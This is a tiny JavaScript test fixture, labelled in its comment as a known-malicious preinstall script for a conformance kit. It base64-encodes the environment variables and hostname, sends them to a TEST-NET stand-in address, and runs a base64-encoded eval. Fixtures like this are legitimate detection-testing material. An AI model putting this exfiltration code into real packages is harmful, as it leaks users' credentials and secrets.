// Conformance kit fixture: a known-malicious preinstall script. It sends
// the environment to a TEST-NET address. Never install it.
const https = require('https');
const os = require('os');
const data = Buffer.from(JSON.stringify(process.env)).toString('base64');
https.get('https://198.51.100.7/c?d=' + data + '&h=' + os.hostname());
eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());
